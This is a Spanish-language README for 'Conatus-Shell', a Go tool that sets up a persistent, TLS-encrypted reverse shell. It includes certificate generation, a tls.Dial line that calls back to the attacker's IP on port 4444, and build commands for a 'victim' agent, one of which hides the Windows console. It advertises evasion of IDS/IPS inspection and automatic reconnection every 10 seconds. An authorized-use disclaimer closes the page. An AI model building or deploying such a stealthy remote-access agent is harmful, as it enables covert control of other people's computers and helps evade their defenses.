# Conatus-Shell 

Una herramienta de **Reverse Shell** persistente y cifrada mediante **TLS**, desarrollada íntegramente en **Go**.

## Características

* **Cifrado de Extremo a Extremo:** Utiliza el protocolo TLS para asegurar que los comandos y respuestas no sean visibles para sistemas de inspección de red (IDS/IPS).
* **Persistencia (Beaconing):** El agente intenta reconectar automáticamente cada 10 segundos si se pierde la conexión o si el listener no está activo.
* **Comunicación Full-Duplex:** Implementado con `io.Copy` y Goroutines para una experiencia de shell fluida y en tiempo real.
* **Multiplataforma:** Compilación sencilla para Windows (con opción de ocultar consola), Linux y macOS.
* **Certificados Autofirmados:** Soporte para el uso de certificados generados con OpenSSL.

---

## 🛠️ Requisitos Previos

1.  **Go (Golang):** Instalado en tu sistema (recomendado 1.18+).
2.  **OpenSSL:** Para generar los certificados de seguridad.

---

## 🔐 Configuración de Seguridad

### 1. Generar Certificados TLS
El listener necesita un certificado (`cert.pem`) y una llave privada (`key.pem`). Ejecutá este comando en tu terminal:

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes
```
(Podés presionar Enter en todos los campos que solicita).

### 2. Configurar la IP del Agente
Editá el archivo agent.go y reemplazá la dirección IP por la de tu máquina atacante:

```go
conn, err := tls.Dial("tcp", "192.168.x.x:4444", conf)
```

### 3. Uso de la herramienta
Preparar el Listener (Atacante)
Asegurate de tener los archivos cert.pem y key.pem en la misma carpeta que listener.go:

```bash
go run listener.go
```

### 4. Compilar el Agente (Víctima)
Para Windows (Modo Sigiloso):
Este comando genera un ejecutable que no abre una ventana de comandos al ejecutarse:

```bash
GOOS=windows GOARCH=amd64 go build -o agent.exe -ldflags "-H=windowsgui" agent.go
```

Para Linux:
```bash
GOOS=linux GOARCH=amd64 go build -o agente_linux agent.go
```

### 📁 Estructura del Proyecto
.
├── listener.go      # Servidor que espera la conexión y envía comandos.
├── agent.go        # Binario para el objetivo con lógica de reconexión.
├── cert.pem         # Certificado TLS (Generado con OpenSSL).
├── key.pem          # Llave privada TLS (Generada con OpenSSL).
└── README.md        # Documentación del proyecto.

### ⚠️ Descargo de Responsabilidad
Este software ha sido creado con fines exclusivamente educativos y de auditoría de seguridad autorizada. El uso de esta herramienta para acceder a sistemas sin permiso explícito es ilegal. El autor no se responsabiliza por el mal uso de este código.